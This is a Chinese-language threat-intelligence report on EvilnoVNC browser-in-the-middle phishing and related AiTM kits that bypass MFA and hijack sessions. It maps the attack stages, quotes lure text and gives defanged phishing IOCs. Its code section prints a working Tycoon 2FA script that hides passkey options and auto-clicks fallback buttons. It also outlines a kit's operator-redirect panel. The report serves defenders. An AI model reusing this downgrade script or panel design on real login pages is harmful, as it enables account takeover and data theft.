# [事件] EvilnoVNC 浏览器中间人远程流式真实登录窗实时绕过 MFA 窃密

* **攻击类型**：密码框诱导（Browser-in-the-Middle 浏览器中间人流式代理与 Adversary-in-the-Middle 实时 MFA 绕过钓鱼）
* **活跃时间与地区**：2017 年 5 月—2026 年 11 月（Unit 42 重点披露 2021 年 9 月—2022 年 11 月在野活动；Push Security 持续追踪至 2026 年 11 月） · 全球企业云身份与 SaaS 生态（微软 2026 年数字防御报告显示 AiTM 占所有已识别钓鱼技术的 44.6%；eSentire 2026 年威胁报告显示 PhaaS 套件涉及 63% 的账号沦陷事件；2022 年中微软披露的 Evilginx2 活动数月内波及超 10,000 个组织；2022 年 11 月 Dropbox 遭 MitM 钓鱼致 130 个私有代码库被窃；Unit 42 2025 年统计显示最快四分之一入侵在 72 分钟内进入数据外泄；ShinyHunters 自 2025 年起借语音钓鱼结合 AiTM 攻陷超 140 个组织并勒索至少 7,000 万美元；Push 追踪的 150 起公开事件中约四分之三最终发生数据窃取）
* **涉事软件与样本**：目标身份平台包括 Microsoft 365 / Entra、Outlook、Google Workspace / Gmail、Okta、GitHub、CircleCI、Dropbox、Salesforce、Snowflake、Jira、Zendesk；涉事 BitM（浏览器中间人）工具包括 `EvilnoVNC`（2022 年 9 月发布，服务端运行真实浏览器并通过 VNC 投射）、`Cuddlephish` 及 2026 年采用 DOM 实时流式重建的套件 `DOMDIFFER`（承接自 `NakedPages`）；关联反向代理与 PhaaS 套件包括 `Evilginx` / `Evilginx2` / `Evilginx 3.0`、`Modlishka`、`Muraena`、`EvilProxy`、`Caffeine`（`caffeines[.]space/Caffeine-OV8.zip`）、`Robin Banks`、`Tycoon 2FA`（2025 年中占微软拦截钓鱼约 62%，2026 年 3 月遭执法联合打击，2026 年 5 月新增设备码钓鱼）、`Sneaky 2FA`（2025 年 11 月集成 BitB 弹窗）、`FlowerStorm`（2026 年引入 JS VM 混淆）、`VoidProxy`、`XXEVITE`（借 Telegram 人工中继并向 Windows 访客投递 RMM 工具）、`Mamba 2FA`、`Whisper 2FA`、`RaccoonO365`（2025 年 9 月微软查封 338 个域名）、`BigBear 2.0`（基于 Evilginx 自动降级 FIDO2/Passkey）、`Forg365`、`Doko's Panel`（ShinyHunters / BlackFile 关联，涉及超 400 个钓鱼域名）及 `Work Panel`（Cordial Spider）；披露钓鱼域名 IOC：`login[.]mcrsfts-passwdupdate[.]com/HMxVQmxZ`、`circle-ci[.]com`、`infollnes-r-us[.]co[.]uk`、`microsoftonlinesupport[.]cf`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：多渠道诱饵投递与反扫描门控（Lure & Gate）

* **行为序列与强迫交互**：
  1. 攻击者不再局限于传统邮件投递，约半数（1/2）钓鱼载荷经由二维码、搜索引擎广告、LinkedIn/Teams 消息或冒充 IT 帮助台的语音钓鱼电话（Vishing）直接发往目标终端（2022 年中 Microsoft 报告的 Evilginx2 活动则通过邮件诱导下载并打开关键 HTML 附件，经多次重定向进入钓鱼页面）。
  2. 钓鱼基础设施普遍前置门控校验（Push 检测显示 95% 的攻击使用机器人防护）：包括 Cloudflare Turnstile 验证、自定义 CAPTCHA（如 Tycoon 2FA 与 FlowerStorm）、浏览器指纹校验、Evilginx2 一次性令牌链接（`lures`，未携带正确路径或非经原 HTML 附件跳转访问时自动重定向至无害站点），以及针对 230 家安全厂商特征与 Selenium、Puppeteer、Playwright 等自动化分析工具的检测；89% 的钓鱼域名存活时间不足两天，且大量逻辑托管在 Cloudflare Workers、Google 或 Amazon S3 重定向等可信基础设施上。
  3. 在 PhaaS 商业化生态下，运营商可通过如 `Caffeine` 之类的控制面板直接配置钓鱼模版（如 `Office V8`）与防爬门控开关，快速投放针对特定企业的页面。
* **真实诱骗原话 / 界面文案**：

> **【PhaaS 平台 Caffeine 面板公告与工具说明（2022 年 10 月—12 月）】**
> * `"We added a Google Captcha to prevent bots from accessing the page [ON/OFF]."`（已添加 Google Captcha 开关以阻止爬虫访问钓鱼页面。）
> * `"Auto remove the password when an invalid password message appears like the office official page."`（当出现密码错误提示时自动清空密码栏，行为与 Office 官方页面一致。）
> * `"We will make the page true login, Bypass 2fa [80% of 2fa logs]."`（将页面升级为真实代理登录，绕过 2FA 验证，可捕获 80% 的双因素认证日志。）

![阶段 1 实景（报告原图）：Unit 42 披露的 PhaaS 平台 Caffeine 后台面板（CAFFEINE STORE），展示其内置反机器人验证与 "Bypass 2fa" 钓鱼套件更新记录](../../assets/report_screenshots/p2_cred/unit42-paloaltonetworks--57d520ed8d_ca72e379.png)

#### 阶段 2：远程真实浏览器流式投射与高仿/画中画登录窗口呈现

* **行为序列与强迫交互**：
  1. 在 `EvilnoVNC`（以及后续的 `Cuddlephish` 与 DOM 流式套件 `DOMDIFFER`）实现的浏览器中间人（BitM）攻击中，攻击者并不在受害者本地重新托管静态仿冒网页，而是在攻击者服务器上启动一个真实的 Chromium/Web 浏览器打开目标官方登录页（如 Microsoft 365、Gmail、Okta 或 GitHub），再通过 HTML5 VNC 画布或实时 DOM 流将界面投射至受害者浏览器标签页中。
  2. 由于画面由远端真实浏览器渲染，受害者看到与官方完全一致的界面、排版、企业定制品牌 Logo 与交互逻辑（包括“忘记密码”等辅助链接，消除了传统仿冒页常见的错别字或死链破绽）；而受害者的鼠标点击与键盘输入通过远端流直接作用于攻击者服务器上的真实浏览器。
  3. 在反向代理（Evilginx2）与画中画（BitB）变体中，部分活动先呈现伪装的中间落地页（如 2022 年 9 月冒充 CircleCI 的 `circle-ci[.]com` 诱导点击 `"Log in with GitHub"`），或直接在网页内部绘制带有真实官方 URL 地址栏图片的虚假浏览器弹窗（如 Ghostwriter、Sneaky 2FA 与 TA419 使用的 BitB 叠加层，以及 2026 年 10 月冒充 ChatGPT、Gemini、Claude 广告工具由操作员实时引导的 BitB 登录框），使用户即便核验弹窗内显示的 URL 也难辨真伪。
* **真实诱骗原话 / 界面文案**：

> **【高仿 Microsoft / Outlook 登录页面与假 CircleCI 落地页引导文案】**
> * `"Sign in"` / `"to continue to Outlook"` / `"Can't access your account?"` / `"Next"`（Unit 42 对比展示的仿冒 Outlook 登录框界面文案，高度复刻官方登录框提示）
> * `"Log in with GitHub"`（2022 年 9 月冒充 CircleCI 站点 `circle-ci[.]com` 的主按钮文案，点击后直接拉起面向 GitHub 的 MitM 凭据窃取页）

![阶段 2 实景（报告原图）：Unit 42 对比左图仿冒 Outlook/Microsoft 登录页与右图 2022 年 11 月原生 Microsoft 官方登录页（缺少 Windows Hello 与安全密钥登录选项）](../../assets/report_screenshots/p2_cred/unit42-paloaltonetworks--57d520ed8d_8d239f3f.png)

#### 阶段 3：端内凭据录入、FIDO2/Passkey 强制降级与实时 MFA 代理完成

* **行为序列与强迫交互**：
  1. 受害者在 EvilnoVNC 远程流式窗口或反向代理页中输入账号邮箱与密码，输入内容立即被攻击者捕获并实时提交至目标 IdP。
  2. 若目标账户已启用防钓鱼的 FIDO2 安全密钥或 Passkey（由于域名绑定，代理无法完成签名验证），`BigBear 2.0` 与 `Tycoon 2FA` 等套件会在前端注入自动化脚本：定期轮询页面 DOM，隐藏 `"Use your passkey"` 选项并自动点击 `"Try another way"` 或跳过通行密钥创建提示的 `"Not now"` 按钮，强行将认证流程降级为可被中间人中继的密码、短信验证码、验证器 OTP 或推送审批。
  3. 目标 IdP 下发 MFA 挑战后，EvilnoVNC 远程画面或反向代理页向受害者实时展示匹配的验证码输入框或数字匹配（Number Matching）提示；在 Vishing + 实时控制面板（如 ShinyHunters 使用的 `Doko's Panel` 与 Cordial Spider 使用的 `Work Panel`）场景中，冒充 IT 支持的来电人员全程语音施压指导受害者输入密码与 OTP 或点击批准推送，后台操作员同时实时切换受害者浏览器所处的验证步骤页面。
* **真实诱骗原话 / 界面文案**：

> **【SSO / Google 认证页被自动化脚本拦截与降级的交互节点文案（Tycoon 2FA 实测）】**
> * `"Use your passkey to confirm it's really you"` / `"Use your passkey"`（认证界面显示的 Passkey 验证提示，攻击脚本自动将此选项置为 `display: none` 且不可点击）
> * `"Only create a passkey if this is your device."` / `"Not now"`（Passkey 启用引导文案，脚本自动触发点击 `"Not now"` 阻止用户绑定通行密钥）
> * `"Try another way"`（切换其他验证方式按钮，攻击脚本自动点击以将用户引导至可被中继的 OTP / 推送验证）

#### 阶段 4：活跃会话原生留存劫持、横向持久化与数据外泄勒索

* **行为序列与强迫交互**：
  1. 受害者完成 MFA 确认后，目标 IdP 向登录浏览器签发有效的已认证会话 Cookie（SSO 会话可打通该 IdP 信任的所有 SaaS 应用）。在 `EvilnoVNC` 等 BitM 架构下，整个登录过程直接在攻击者控制的远端真实浏览器内完成，会话原生落入攻击者会话环境而无需跨设备重放 Cookie，从而规避了检测代理或异地会话重放的防御机制（甚至规避 Chrome DBSC 等仅防 Cookie 异机复制的防护）；在反向代理模式下，攻击者截取会话 Cookie 后导入本地浏览器（`Modlishka` 支持自动启动注入窃得 Cookie 的受控 Chrome 实例），并将受害者重定向回官网以掩盖异常。
  2. 攻击者在数分钟内注册新的自有 MFA 验证器、Passkey 或受信任设备以实现持久化（即使受害者随后重置密码，已窃取的会话及新绑定 MFA 仍持续有效）。
  3. 攻击者利用 SSO 会话快速翻查受害者邮箱与关联企业应用：在 2022 年 7 月微软披露的活动中，攻击者持续检索 Outlook 中的财务邮件与附件寻找支付欺诈机会；在 2022 年 9 月 GitHub 活动中，攻击者立即生成个人访问令牌（PAT）或添加自有 SSH 公钥，同年 11 月 Dropbox 亦因此类 MitM 攻击被窃取并复制 130 个私有代码仓库；在 2025—2026 年的语音+AiTM 活动（如 ShinyHunters）中，攻击者从 Salesforce、Snowflake、Jira、GitHub、Zendesk 批量导出企业数据并实施公开威胁勒索。

---

### 真实样本静态逆向与代码对抗特征

* **Tycoon 2FA 前端 DOM 劫持实现 Passkey 降级（Push Security 披露）**：
  攻击脚本通过每 500 毫秒执行一次定时器轮询认证页面 DOM 元素，自动化隐藏 Passkey 登录入口并自动点击降级按钮，迫使支持无密码/硬件密钥的账户退回至可被中间人中继的传统 MFA：
  ```javascript
  // 隐藏 "Use your passkey" 选项，使其不可见且无法点击
  function removePasskey() {
      var challengeList = document.querySelectorAll(".aZvCDf");
      if (challengeList) {
          challengeList.forEach((challenge) => {
              if (challenge.innerText == "Use your passkey") {
                  challenge.style.pointerEvents = "none";
                  challenge.style.display = "none";
              }
          });
      }
  }
  var intervalID3 = setInterval(removePasskey, 500);

  // 自动点击 "Not now" 阻止用户创建 Passkey
  function skipEnablePasskey() {
      var buttons = document.querySelectorAll(".VfPpkd-vQzf8d");
      var isEnablePasskeyPage = Array.from(
          document.querySelectorAll(".dMNVAe")
      ).find((element) => {
          return element.textContent.startsWith("Only create a passkey if this is your device.");
      });
      if (isEnablePasskeyPage) {
          buttons.forEach((element) => {
              if (element.textContent == "Not now") {
                  element.click();
                  clearInterval(intervalID4);
              }
          });
      }
  }
  var intervalID4 = setInterval(skipEnablePasskey, 500);

  // 检测 "#headingText" 为 Passkey 验证页时自动点击 "Try another way"
  function skipPasskey() {
      var header = document.querySelector("#headingText");
      if (header.textContent == "Use your passkey to confirm it's really you") {
          var skip_button = Array.from(document.querySelectorAll("button")).find(
              (element) => element.textContent.startsWith("Try another way")
          );
          if (skip_button) {
              skip_button.click();
              clearInterval(intervalID5);
          }
      }
  }
  var intervalID5 = setInterval(skipPasskey, 500);
  ```
* **Doko's Panel 实时会话追踪与操控架构（Push Security 披露）**：
  样本 `client.js` 头部设计注释显示了 AI 辅助生成的典型面板协同机制：为每个浏览器生成/读取唯一 UUID 持久化于 `localStorage` 与 Cookie（`token`、`okta_token` 均设 24 小时有效期），为每个标签页生成 `window_id`（仅存 `sessionStorage`），并在门控页（`/index.php`）与等待处理页每 2 秒轮询 `/backend.php?action=check_redirect` 接收操作员后台下发的实时页面跳转指令，同时发送心跳维持会话，所有表单提交均携带 `window.__token` 回传日志。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Meddler-in-the-Middle Phishing Attacks Explained - Unit 42](https://unit42.paloaltonetworks.com/meddler-phishing-attacks)
  * [AiTM phishing: How adversary-in-the-middle kits bypass MFA - Push Security](https://pushsecurity.com/blog/phishing-2-0-how-phishing-toolkits-are-evolving-with-aitm)
